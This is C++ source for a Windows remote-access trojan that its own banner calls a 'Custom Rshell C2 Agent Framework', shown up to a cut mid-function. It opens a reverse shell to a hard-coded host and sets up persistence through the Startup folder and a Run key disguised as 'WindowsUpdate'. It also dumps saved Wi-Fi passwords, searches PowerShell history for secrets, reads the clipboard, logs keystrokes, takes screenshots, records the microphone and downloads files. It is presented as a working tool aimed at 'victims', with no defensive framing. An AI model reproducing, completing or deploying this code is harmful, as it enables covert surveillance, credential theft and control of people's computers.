#include <iostream>
#include <winsock2.h>
#include <windows.h>
#include <cstdio>
#include <cstring>
#include <random>
#include <thread>
#include <string>
#include <winternl.h>
#include <chrono>
#include <shlobj.h>
#include <urlmon.h>
#include <sstream>
#include <iomanip>
#include <mmsystem.h>
#include <tlhelp32.h>
#include <shellapi.h>
#include <string>

#pragma comment(lib, "Shell32.lib")
#pragma comment(lib, "ws2_32.lib")

using namespace std;

string toLower(string s);
string returnPrompt();
string returnCommandPannel();
void messagesFlood(string msg, int count);
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam);
LRESULT CALLBACK KeylogProc(int nCode, WPARAM wParam, LPARAM lParam);
static string gKeylogBuffer;

int main() {
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        return 1;
    }

    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) {
        return 1;
    }

    sockaddr_in serverAddr;
    serverAddr.sin_family = AF_INET;
    serverAddr.sin_port = htons(5555);
    serverAddr.sin_addr.s_addr = inet_addr("192.168.7.24"); // change here

    if (connect(sock, (sockaddr*)&serverAddr, sizeof(serverAddr)) != 0) {
        return 1;
    }

    string red = "\033[1;31m";
    string green = "\033[1;32m";
    string yellow = "\033[1;33m";
    string blue = "\033[1;34m";
    string cyan = "\033[1;36m";
    string reset = "\033[0m";

    string banner = "\r\n";
    banner += cyan + "=======================================================\r\n";
    banner += red + "   _____ _    _ ______ ______ _   _ \r\n";
    banner += red + "  / ____| |  | |  ____|  ____| \\ | |\r\n";
    banner += red + " | |    | |__| | |__  | |__  |  \\| |\r\n";
    banner += red + " | |    |  __  |  __| |  __| | . ` |\r\n";
    banner += red + " | |____| |  | | |____| |____| |\\  |\r\n";
    banner += red + "  \\_____|_|  |_|______|______|_| \\_|\r\n";
    banner += cyan + "=======================================================\r\n";
    banner += yellow + "[!] Custom Rshell C2 Agent Framework\r\n";
    banner += green + "[+] Connection established successfully!\r\n";
    banner += cyan + "-------------------------------------------------------\r\n";
    banner += blue + "          [ COMMAND PANEL ]\r\n";
    banner += cyan + "-------------------------------------------------------\r\n";

    auto addRow = [&](const string& cmd, const string& desc) {
        std::ostringstream ss;
        ss << " " << std::left << std::setw(22) << cmd << " | " << desc << "\r\n";
        banner += reset + ss.str();
    };

    addRow("COMMAND", "DESCRIPTION");
    banner += cyan + "-------------------------------------------------------\r\n";
    addRow("sysinfo", "Gather victim system information");
    addRow("persist", "Copy agent to Startup folder");
    addRow("popup <msg>", "Spawn a MessageBox on victim");
    addRow("popflood <msg> <count>", "Flood the screen with popups");
    addRow("download <url> <path>", "Download a remote file to disk");
    addRow("screenshot <path>", "Capture victim screen as BMP");
    addRow("getclipboard", "Get current clipboard of target user");
    addRow("kill <pid>", "Kill process on target by PID");
    addRow("rg_persist", "Add Registry Run key persistence");
    addRow("wifi", "List saved Wi-Fi SSIDs + passwords");
    addRow("histenum", "List keywords (.env/passwd...) from PS history");
    addRow("getip", "List all IP interfaces on the target machine");
    addRow("wallpaper <path>", "set wallpaper on target machine");
    addRow("record <sec>", "record mic for x sec and save to a .wav");
    addRow("lockkeys <sec>", "lock all user's key input for x sec");
    addRow("proc", "list all current running processes with their owners");
    addRow("keylogger <sec>", "log and list all user input done in x seconds");
    addRow("openurl <url>", "launch a custom url on user's default browser");
    addRow("monitoroff", "turn user's screen blank until user input");
    addRow("beep <freq> <ms> <count>", "make a beep sound for a certain time and freq");
    addRow("show cmd", "List this command panel");
    addRow("exit", "Terminate the connection");
    banner += cyan + "-------------------------------------------------------\r\n";
    banner += yellow + "[!] also acts as a regular reverse shell\r\n";
    banner += cyan + "=======================================================\r\n\r\n" + reset;
    
    send(sock, banner.c_str(), banner.length(), 0);

    string initialPrompt = returnPrompt();
    send(sock, initialPrompt.c_str(), initialPrompt.length(), 0);

    char commandBuffer[1024];

    while (true) {
        memset(commandBuffer, 0, sizeof(commandBuffer));
        
        int bytesReceived = recv(sock, commandBuffer, sizeof(commandBuffer), 0);
        if (bytesReceived <= 0) {
            break;
        }

        string command(commandBuffer);
        string cleanCommand = command;
        
        while (!cleanCommand.empty() && (cleanCommand.back() == '\n' || cleanCommand.back() == '\r')) {
            cleanCommand.pop_back();
        }

        if (cleanCommand.empty()) {
            continue;
        }

        if (cleanCommand.rfind("cd ", 0) == 0) {
            string path = cleanCommand.substr(3);
            
            if (!SetCurrentDirectoryA(path.c_str())) {
                string err = "The system cannot find the path specified.\r\n";
                send(sock, err.c_str(), err.length(), 0);
            }
            
            string prompt = returnPrompt();
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue; 
        }

        if (cleanCommand == "exit") {
            break; 
        }

        if (cleanCommand == "persist") {
            char appdataPath[1024];
            char currentPath[1024];
            
            GetModuleFileNameA(NULL, currentPath, sizeof(currentPath));
            GetEnvironmentVariableA("APPDATA", appdataPath, sizeof(appdataPath));
            
            string destPath = string(appdataPath) + "\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\client.exe";
            
            if (CopyFileA(currentPath, destPath.c_str(), false) == 0) {
                string err = "[-] persistence failed!\r\n";
                send(sock, err.c_str(), err.length(), 0);
            } else {
                string success = "[+] persistence succeeded!\r\n";
                send(sock, success.c_str(), success.length(), 0);
            }
            
            string prompt = returnPrompt();
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand.rfind("popup", 0) == 0) {
            string textFromAttacker;
            
            if (cleanCommand.length() > 6) {
                textFromAttacker = cleanCommand.substr(6);
            } else {
                textFromAttacker = "your device has ran into an error!";
            }

            MessageBoxA(NULL, textFromAttacker.c_str(), NULL, MB_ABORTRETRYIGNORE);
            
            string msg = "[+] popup executed on victim!\r\n";
            send(sock, msg.c_str(), msg.length(), 0);
            
            string prompt = returnPrompt();
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue; 
        }

        if (cleanCommand.rfind("popflood ", 0) == 0) {
            string args = cleanCommand.substr(9); 
            
            size_t lastSpace = args.find_last_of(' ');
            
            string msg;
            int count = 0;

            if (lastSpace != string::npos) {
                msg = args.substr(0, lastSpace);
                string countStr = args.substr(lastSpace + 1);
                
                try {
                    count = stoi(countStr);
                } catch (...) {
                    count = 1; 
                }
            } else {
                msg = args;
                count = 1; 
            }

            std::thread myThread(messagesFlood, msg, count);
            myThread.detach(); 
            
            string floodSuccess = "[+] flood is being performed on target!\r\n";
            string prompt = returnPrompt();
            send(sock, floodSuccess.c_str(), floodSuccess.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand == "sysinfo") {
            char pcName[256];
            char userName[256];
            char domainName[256];
            string prompt = returnPrompt();
            string osVersion = "unknown";
            BOOL isAdmin = IsUserAnAdmin();
            RTL_OSVERSIONINFOW osInfo;
            DWORD pcnSize = sizeof(pcName);
            DWORD pcuSize = sizeof(userName);
            DWORD domSize = sizeof(domainName);
            osInfo.dwOSVersionInfoSize = sizeof(OSVERSIONINFOA);

            GetComputerNameA(pcName, &pcnSize);
            GetUserNameA(userName, &pcuSize);
            GetComputerNameExA(ComputerNameDnsDomain, domainName, &domSize);

            osInfo.dwOSVersionInfoSize = sizeof(RTL_OSVERSIONINFOW);

            typedef LONG (WINAPI* RtlGetVersionPtr)(PRTL_OSVERSIONINFOW);
            RtlGetVersionPtr RtlGetVersion = (RtlGetVersionPtr)GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlGetVersion");

            if (RtlGetVersion != nullptr) {
                if (RtlGetVersion(&osInfo) == 0) {
                    osVersion = to_string(osInfo.dwMajorVersion) + "." + to_string(osInfo.dwBuildNumber);
                    
                    if (osInfo.dwBuildNumber >= 22000) {
                        osVersion += " (Windows 11)";
                    } else {
                        osVersion += " (Windows 10)";
                    }
                }
            }

            string domainStr = string(domainName);

            if (domainStr.empty()) {
                domainStr = "None";
            }
            
            string result = "\r\n[+] --- SYSTEM INFO ---\r\n";
            result += " + Hostname - " + string(pcName) + "\r\n";
            result += " + Username - " + string(userName) + "\r\n";
            result += " + Domain   - " + domainStr + "\r\n";
            result += " + OSVSN    - " + string(osVersion) + "\r\n";
            result += " + isAdmin  - " + string(isAdmin ? "true" : "false") + "\r\n";
            result += " ---------------------\r\n\r\n";

            send(sock, result.c_str(), result.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand.rfind("download", 0) == 0) {
            string args = cleanCommand.substr(9);
            size_t lastSpace = args.find_last_of(' ');
            string startedSuccessfully = "The download started successfully.\r\n";
            string badArgsError = "Bad args were passed!\r\n";
            string badMemoryError = "The buffer length is invalid, or there is insufficient memory to complete the operation.\r\n";
            string downloadFilureError = "The specified resource or callback interface was invalid.\r\n";
            string path = "";
            string url = "";
            string prompt = returnPrompt();
            string pathStr;

            if (lastSpace != string::npos) {
                url = args.substr(0, lastSpace);
                pathStr = args.substr(lastSpace + 1);
            }

            else {
                send(sock, badArgsError.c_str(), badArgsError.length(), 0);
                continue;
            }

            HRESULT ecode = URLDownloadToFileA(NULL, url.c_str(), pathStr.c_str(), 0, NULL);
            if (ecode == S_OK) {
                send(sock, startedSuccessfully.c_str(), startedSuccessfully.length(), 0);
            }

            else if (ecode == E_OUTOFMEMORY) {
                send(sock, badMemoryError.c_str(), badMemoryError.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            else {
                send(sock, downloadFilureError.c_str(), downloadFilureError.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            string downloadSuccess = "successfully downloaded " + url + " to path " + pathStr + "\r\n";

            send(sock, downloadSuccess.c_str(), downloadSuccess.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;        
        }

        if (cleanCommand == "show cmd") {
            string pannel = returnCommandPannel();
            string prompt = returnPrompt();
            send(sock, pannel.c_str(), pannel.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue; 
        }

        if (cleanCommand == "screenshot" || cleanCommand.rfind("screenshot ", 0) == 0) {
            string savePath = "screen.bmp";
            if (cleanCommand.length() > 11) {
                savePath = cleanCommand.substr(11);
            }

            int width = GetSystemMetrics(SM_CXSCREEN);
            int height = GetSystemMetrics(SM_CYSCREEN);

            HDC screenDC = GetDC(NULL);
            HDC memDC = CreateCompatibleDC(screenDC);
            HBITMAP bitmap = CreateCompatibleBitmap(screenDC, width, height);
            HBITMAP oldBitmap = (HBITMAP)SelectObject(memDC, bitmap);

            BitBlt(memDC, 0, 0, width, height, screenDC, 0, 0, SRCCOPY);

            SelectObject(memDC, oldBitmap);

            BITMAPINFO bmi{};
            bmi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
            bmi.bmiHeader.biWidth = width;
            bmi.bmiHeader.biHeight = height;
            bmi.bmiHeader.biPlanes = 1;
            bmi.bmiHeader.biBitCount = 24;
            bmi.bmiHeader.biCompression = BI_RGB;

            int rowStride = (width * 3 + 3) & ~3;
            std::vector<uint8_t> pixelBuffer(rowStride * height);

            int result = GetDIBits(screenDC, bitmap, 0, height, pixelBuffer.data(), &bmi, DIB_RGB_COLORS);

            string statusMsg;
            if (result != 0) {
                FILE* f = fopen(savePath.c_str(), "wb");
                if (f != NULL) {
                    BITMAPFILEHEADER fileHeader{};
                    fileHeader.bfType = 0x4D42;
                    fileHeader.bfOffBits = sizeof(BITMAPFILEHEADER) + sizeof(BITMAPINFOHEADER);
                    fileHeader.bfSize = fileHeader.bfOffBits + static_cast<DWORD>(pixelBuffer.size());

                    fwrite(&fileHeader, sizeof(BITMAPFILEHEADER), 1, f);
                    fwrite(&bmi.bmiHeader, sizeof(BITMAPINFOHEADER), 1, f);
                    fwrite(pixelBuffer.data(), 1, pixelBuffer.size(), f);
                    fclose(f);

                    FILE* sf = fopen(savePath.c_str(), "rb");
                    if (sf != NULL) {
                        fseek(sf, 0, SEEK_END);
                        long fileSize = ftell(sf);
                        fseek(sf, 0, SEEK_SET);

                        string remoteName = savePath;
                        size_t slash = remoteName.find_last_of("\\/");
                        if (slash != string::npos) {
                            remoteName = remoteName.substr(slash + 1);
                        }

                        string header = "FILE_START " + remoteName + " " + to_string(fileSize) + "\n";
                        send(sock, header.c_str(), header.length(), 0);

                        char fileBuf[4096];
                        size_t bytesRead;
                        while ((bytesRead = fread(fileBuf, 1, sizeof(fileBuf), sf)) > 0) {
                            send(sock, fileBuf, bytesRead, 0);
                        }

                        fclose(sf);
                    }

                    statusMsg = "[+] Screenshot saved as " + savePath + "\r\n";
                } else {
                    statusMsg = "[-] Failed to open screen.bmp for writing\r\n";
                }
            } else {
                statusMsg = "[-] GetDIBits failed\r\n";
            }

            DeleteObject(bitmap);
            DeleteDC(memDC);
            ReleaseDC(NULL, screenDC);

            send(sock, statusMsg.c_str(), statusMsg.length(), 0);
            string prompt = returnPrompt();
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand == "getclipboard") {
            string statusMsg = "";
            string prompt = returnPrompt();

            OpenClipboard(NULL);
            HANDLE hdata = GetClipboardData(CF_TEXT);

            if (hdata == NULL) {
                statusMsg = "[-] Clipboard empty or not text\r\n";
                send(sock, statusMsg.c_str(), statusMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            LPVOID locked = GlobalLock(hdata);
            char* text = static_cast<char*>(locked);

            GlobalUnlock(hdata);
            CloseClipboard();

            send(sock, std::string(text).c_str(), std::string(text).length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand.rfind("kill ", 0) == 0) {
            string pidStr = cleanCommand.substr(5);
            int intPid = 0;

            try {
                intPid = stoi(pidStr);
            } catch (...) {
                string eMsg = "[-] invalid PID\r\n";
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                string prompt = returnPrompt();
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            string prompt = returnPrompt();
            HANDLE ps = OpenProcess(PROCESS_TERMINATE, FALSE, intPid);

            if (ps == NULL) {
                DWORD err = GetLastError();
                string eMsg;
                if (err == 5) {
                    eMsg = "[-] ERROR_ACCESS_DENIED (not enough privileges / protected process)\r\n";
                } else if (err == 87) {
                    eMsg = "[-] ERROR_INVALID_PARAMETER (PID does not exist)\r\n";
                } else {
                    eMsg = "[-] OpenProcess failed, error code: " + to_string(err) + "\r\n";
                }
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            if (TerminateProcess(ps, 1) == 0) {
                DWORD err = GetLastError();
                string eMsg;
                if (err == 5) {
                    eMsg = "[-] TerminateProcess: ERROR_ACCESS_DENIED\r\n";
                } else {
                    eMsg = "[-] TerminateProcess failed, error code: " + to_string(err) + "\r\n";
                }
                CloseHandle(ps);
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            CloseHandle(ps);
            string okMsg = "[+] Process " + to_string(intPid) + " terminated\r\n";
            send(sock, okMsg.c_str(), okMsg.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand == "rg_persist") {
            char bufferEXEPath[1024];
            string prompt = returnPrompt();
            string eMsg = "[-] rg_persist failed.\r\n";
            DWORD modelName = GetModuleFileNameA(NULL, bufferEXEPath, sizeof(bufferEXEPath));
            HKEY hKey;
            LSTATUS ecode = RegCreateKeyA(
                HKEY_CURRENT_USER,                                         // hKey
                "Software\\Microsoft\\Windows\\CurrentVersion\\Run",      // lpSubKey
                &hKey                                                      // phkResult (out)
            );

            if (ecode != ERROR_SUCCESS) {
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            const char* val = bufferEXEPath;
            LSTATUS wcode = RegSetValueExA(
                hKey,                          // hKey from above
                "WindowsUpdate",               // lpValueName
                0,                             // Reserved (must be 0)
                REG_SZ,                        // dwType
                (const BYTE*)val,              // lpData
                (DWORD)(strlen(val) + 1)       // cbData (include null terminator)
            );

            if (wcode != ERROR_SUCCESS) {
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            RegCloseKey(hKey);
            eMsg = "[+] rg_persist successfully ran on the target machine.\r\n";
            send(sock, eMsg.c_str(), eMsg.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand == "wifi") {
            FILE* pipe = _popen("netsh wlan show profiles", "r");
            std::vector<std::string> userProfiles;

            if (pipe != NULL) {
                char outputBuffer[1024];
                string output;

                while (fgets(outputBuffer, sizeof(outputBuffer), pipe) != NULL) {
                    output += outputBuffer;
                }

                std::istringstream iss(output);
                std::string line;
                while (std::getline(iss, line)) {
                    if (line.find("All User Profile") != std::string::npos) {
                        size_t colon = line.find(':');     
                        if (colon != std::string::npos) {
                            std::string name = line.substr(colon + 1);   

                            while (!name.empty() && (name.front() == ' ' || name.front() == '\t')) {
                                name.erase(name.begin());
                            }

                            while (!name.empty() && (name.back() == '\r' || name.back() == '\n' || name.back() == ' ')) {
                                name.pop_back();
                            }
                            if (!name.empty() && name != "<None>") userProfiles.push_back(name);
                        }
                    }
                }

                _pclose(pipe);

                string res = "\n[+] Saved Wi-Fi Profiles\r\n";
                res += "========================================\r\n";
                res += " SSID                    | Password\r\n";
                res += "----------------------------------------\r\n";

                for (const auto& profile : userProfiles) {
                    string cmd = "netsh wlan show profile name=\"" + profile + "\" key=clear";
                    FILE* newPipe = _popen(cmd.c_str(), "r");

                    if (newPipe != NULL) {
                        char outputBuffer[1024];
                        string profileNetshOutput;

                        while (fgets(outputBuffer, sizeof(outputBuffer), newPipe) != NULL) {
                            profileNetshOutput += outputBuffer;
                        }

                        _pclose(newPipe);

                        string psk = "(no key)";                 // default, for profiles without Key Content
                        std::istringstream iss2(profileNetshOutput);
                        std::string line2;
                        while (std::getline(iss2, line2)) {
                            if (line2.find("Key Content") != std::string::npos) {
                                size_t c = line2.find(':');
                                if (c != std::string::npos) {
                                    psk = line2.substr(c + 1);
                                    break;                
                                }
                            }
                        }

                    while (!psk.empty() && (psk.front() == ' ' || psk.front() == '\t')) psk.erase(psk.begin());
                    while (!psk.empty() && (psk.back() == '\r' || psk.back() == '\n' || psk.back() == ' ')) psk.pop_back();
                    std::ostringstream row;
                    row << " " << std::left << std::setw(24) << profile << "| " << psk << "\r\n";
                    res += row.str();
                    }
                    else {
                        res += " - " + profile + " | (failed to query)\r\n";
                    }
                }

                res += "========================================\r\n\n";
                send(sock, res.c_str(), res.length(), 0);
                string prompt = returnPrompt();
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }
        }

        if (cleanCommand == "histenum") {
            char appdataPath[1024];
            string res = "\r\n";
            int total = 0;
            int hits = 0;
            string prompt = returnPrompt();
            GetEnvironmentVariableA("APPDATA", appdataPath, sizeof(appdataPath));
            string historyPath = string(appdataPath) + "\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt";
            string eMsg = "[-] no PowerShell history file";
            FILE* f = fopen(historyPath.c_str(), "r");

            if (f == NULL) {
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

        std::vector<std::string> keywords = {
            "password",
            "passwd",
            "pass=",
            "secret",
            "token",
            "api_key",
            "apikey",
            "key=",
            "ssh",
            "id_rsa",
            "mysql",
            "psql",
            "login",
            "cred",
            "env",
            "bearer"
        };

        char line[1024];
        while (fgets(line, sizeof(line), f)) {
            string original = line;
            string lower = toLower(original);

            for (const auto& kw : keywords) {
                if (lower.find(kw) != string::npos) {
                    res += red + original + reset + "\r\n";
                    hits++;
                    break;
                }
            }

            total++;
        }

        fclose(f);

        string header = "\n[+] PowerShell History (" + to_string(total) + " lines, "
                        + to_string(hits) + " hits)\r\n"
                        + "----------------------------------------\r\n";

        if (hits == 0) {
            header += "[-] no sensitive lines found\r\n";
        }

        res = header + res;
        send(sock, res.c_str(), res.length(), 0);
        send(sock, prompt.c_str(), prompt.length(), 0);
        continue;

        }

        if (cleanCommand == "getip") {
            FILE* newPipe = _popen("ipconfig | findstr /i IPv4", "r");
            string prompt = returnPrompt();

            if (newPipe != NULL) {
                char outputBuffer[1024];

                while (fgets(outputBuffer, sizeof(outputBuffer), newPipe)) {
                send(sock, outputBuffer, strlen(outputBuffer), 0);
            }

            _pclose(newPipe);
            
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
            }
        }

        if (cleanCommand.rfind("wallpaper", 0) == 0) {
            std::string pathToNewWallpaper = "";
            string prompt = returnPrompt();
            string eMsg = "[-] usage is: wallpaper <pathToNewImage>\r\n";

            if (cleanCommand.length() > 10) {
                pathToNewWallpaper = cleanCommand.substr(10);
            } 
            
            else {
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            int eCode = SystemParametersInfoA(SPI_SETDESKWALLPAPER, 0, const_cast<char*>(pathToNewWallpaper.c_str()), SPIF_UPDATEINIFILE | SPIF_SENDCHANGE);
            if (eCode == 0) {
                eMsg = "[-] failed to set the new wallpaper from path: " + pathToNewWallpaper + "\r\n";
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            eMsg = "[+] wallpaper successfully set on target machine\r\n";
            send(sock, eMsg.c_str(), eMsg.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;            
        }

        if (cleanCommand.rfind("record", 0) == 0) {
            string eMsg = "[-] usage: record <secondsToRecord>\r\n";
            string prompt = returnPrompt();
            int secondsToRecord;

            if (cleanCommand.length() > 7 && cleanCommand[6] == ' ') {
                string secStr = cleanCommand.substr(7);
                try {
                    secondsToRecord = stoi(secStr);
                    if (secondsToRecord <= 0) {
                        throw invalid_argument("Must be positive");
                    }

                } catch (const exception&) {
                    send(sock, eMsg.c_str(), eMsg.length(), 0);
                    send(sock, prompt.c_str(), prompt.length(), 0);
                    continue;
                }
            }

            string waitMsg = "[*] recording mic for " + to_string(secondsToRecord) + " seconds....\r\n";
            MCIERROR eCode;
            try {  
                eCode = mciSendStringA("open new type waveaudio alias recsound", NULL, 0, NULL);
                eCode = mciSendStringA("record recsound", NULL, 0, NULL);
                send(sock, waitMsg.c_str(), waitMsg.length(), 0);
                Sleep((secondsToRecord + 1) * 1000);
                eCode = mciSendStringA("stop recsound", NULL, 0, NULL);
                eCode = mciSendStringA("save recsound rec.wav", NULL, 0, NULL);
                eCode = mciSendStringA("close recsound", NULL, 0, NULL);
            } catch (exception) {
                eMsg = "[-] failed to record mic\r\n";
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            eMsg = "[+] successfully recorded mic! saved to rec.wav\r\n";
            send(sock, eMsg.c_str(), eMsg.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand.rfind("lockkeys", 0) == 0) {
            string prompt = returnPrompt();
            string eMsg = "[-] usage: lockkeys <secondsToLock>\r\n";
            int seconds = 0;

            if (cleanCommand.length() > 9 && cleanCommand[8] == ' ') {
                string secStr = cleanCommand.substr(9);

                try {
                    seconds = stoi(secStr);
                } catch (const exception&) {
                    send(sock, eMsg.c_str(), eMsg.length(), 0);
                    send(sock, prompt.c_str(), prompt.length(), 0);
                    continue;
                }
                if (seconds <= 0 || seconds > 300) {
                    send(sock, eMsg.c_str(), eMsg.length(), 0);
                    send(sock, prompt.c_str(), prompt.length(), 0);
                    continue;
                }
            } else {
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            std::thread([seconds, sock]() {
                DWORD tid = GetCurrentThreadId();

                MSG msg;
                PeekMessageA(&msg, NULL, WM_USER, WM_USER, PM_NOREMOVE);

                HHOOK hhook = SetWindowsHookExA(
                    WH_KEYBOARD_LL,
                    LowLevelKeyboardProc,
                    GetModuleHandleA(NULL),
                    0
                );

                if (hhook == NULL) {
                    DWORD err = GetLastError();
                    string errMsg = "[!] SetWindowsHookEx failed, err=" + to_string(err) + "\r\n";
                    send(sock, errMsg.c_str(), errMsg.length(), 0);
                    return;
                }


                std::thread([tid, seconds]() {
                    Sleep(seconds * 1000);
                    PostThreadMessageA(tid, WM_QUIT, 0, 0);
                }).detach();

                while (GetMessageA(&msg, NULL, 0, 0) > 0) {
                    TranslateMessage(&msg);
                    DispatchMessageA(&msg);
                }

                UnhookWindowsHookEx(hhook);
            }).detach();

            eMsg = "[+] lock initiated for " + to_string(seconds) + " seconds\r\n";
            send(sock, eMsg.c_str(), eMsg.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand == "proc") {
            FILE* newPipe = _popen("tasklist /v", "r");
            string prompt = returnPrompt();
            string eMsg = "\n[-] failed to open cmd pipe\r\n";
            string startMsg = "\n[*] running proc scan.... (this might take a couple of minutes)\r\n";
            send(sock, startMsg.c_str(), startMsg.length(), 0);

            if (newPipe != NULL) {
                char outputBuffer[1024];
                string output;

                while (fgets(outputBuffer, sizeof(outputBuffer), newPipe) != NULL) {
                    output += outputBuffer;
                }

                _pclose(newPipe);

                eMsg = "\n[+] successfully finished dumping all running procs\r\n";
                send(sock, output.c_str(), output.length(), 0);
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            else {
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }
        }

        if (cleanCommand.rfind("keylogger", 0) == 0) {
            string prompt = returnPrompt();
            string eMsg = "[-] usage: keylogger <secondsToLogFor>\r\n";
            int seconds = 0;

            if (cleanCommand.length() > 10 && cleanCommand[9] == ' ') {
                string secStr = cleanCommand.substr(10);

                try {
                    seconds = stoi(secStr);
                } catch (const exception&) {
                    send(sock, eMsg.c_str(), eMsg.length(), 0);
                    send(sock, prompt.c_str(), prompt.length(), 0);
                    continue;
                }
                if (seconds <= 0 || seconds > 300) {
                    send(sock, eMsg.c_str(), eMsg.length(), 0);
                    send(sock, prompt.c_str(), prompt.length(), 0);
                    continue;
                }
            } else {
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            std::thread([seconds, sock]() {
                DWORD tid = GetCurrentThreadId();

                MSG msg;
                PeekMessageA(&msg, NULL, WM_USER, WM_USER, PM_NOREMOVE);
                gKeylogBuffer.clear();
                
                HHOOK hhook = SetWindowsHookExA(
                    WH_KEYBOARD_LL,
                    KeylogProc,
                    GetModuleHandleA(NULL),
                    0
                );

                if (hhook == NULL) {
                    DWORD err = GetLastError();
                    string errMsg = "[!] SetWindowsHookEx failed, err=" + to_string(err) + "\r\n";
                    send(sock, errMsg.c_str(), errMsg.length(), 0);
                    return;
                }


                std::thread([tid, seconds]() {
                    Sleep(seconds * 1000);
                    PostThreadMessageA(tid, WM_QUIT, 0, 0);
                }).detach();

                while (GetMessageA(&msg, NULL, 0, 0) > 0) {
                    TranslateMessage(&msg);
                    DispatchMessageA(&msg);
                }

                UnhookWindowsHookEx(hhook);

                string res = "\n[+] keylogger captured " + to_string(gKeylogBuffer.size()) + " chars:\r\n";
                res += gKeylogBuffer + "\r\n";
                send(sock, res.c_str(), res.length(), 0);
                string p = returnPrompt();
                send(sock, p.c_str(), p.length(), 0);
            }).detach();

            eMsg = "[+] keylogger started for " + to_string(seconds) + " seconds\r\n";
            send(sock, eMsg.c_str(), eMsg.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue; 
        }

        if (cleanCommand.rfind("openurl", 0) == 0) {
            string url = cleanCommand.substr(8);
            string prompt = returnPrompt();
            string eMsg = "[+] successfully launched user's browser url: " + url + "\r\n";

            HINSTANCE cast = ShellExecuteA(NULL, "open", url.c_str(), NULL, NULL, SW_SHOWNORMAL);
            if (reinterpret_cast<INT_PTR>(cast) <= 32) {
                eMsg = "[-] failed to launch user's browser on url: " + url + "\r\n";
                send(sock, eMsg.c_str(), eMsg.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue; 
            }

            send(sock, eMsg.c_str(), eMsg.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue; 
        }

        if (cleanCommand == "monitoroff") {
            SendMessage(HWND_BROADCAST, WM_SYSCOMMAND, SC_MONITORPOWER, 2);
            string prompt = returnPrompt();
            string eMsg = "[+] user's display is now off\r\n";

            send(sock, eMsg.c_str(), eMsg.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);
            continue;
        }

        if (cleanCommand.rfind("beep ", 0) == 0) {
            string args = cleanCommand.substr(5);
            int freq = 0, ms = 0, count = 1;
            string failErr  = "[!] Beep failed (no audio device or invalid freq)\r\n";
            string prompt = returnPrompt();

            try {
                size_t sp1 = args.find(' ');
                if (sp1 == string::npos) throw invalid_argument("need freq and ms");
                freq = stoi(args.substr(0, sp1));

                string rest = args.substr(sp1 + 1);
                size_t sp2 = rest.find(' ');
                if (sp2 == string::npos) {
                    ms = stoi(rest);
                } else {
                    ms = stoi(rest.substr(0, sp2));
                    count = stoi(rest.substr(sp2 + 1));
                }
            } catch (const exception&) {
                string parseErr = "[-] invalid args: usage beep <freq> <ms> [count]\r\n";
                send(sock, parseErr.c_str(), parseErr.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

